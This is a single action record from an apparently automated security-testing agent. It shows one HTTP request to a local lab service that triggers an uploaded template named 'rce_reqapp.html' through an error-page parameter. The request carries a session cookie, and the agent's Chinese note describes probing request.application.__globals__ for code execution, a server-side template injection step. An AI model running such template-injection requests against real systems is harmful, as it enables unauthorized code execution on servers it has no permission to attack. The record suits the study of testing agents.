# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 触发request.application.__globals__模板include验证间接路径

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若200且含globals键则记录可用对象；若500则尝试lipsum或结束子任务","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4","keyword":"os","method":"GET","query-params":"error_type=images/rce_reqapp.html\u0026error_message=test","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32788/error"},"human_readable_thought":"触发request.application.__globals__模板include验证间接路径","identifier":"trigger_reqapp_include"}
```

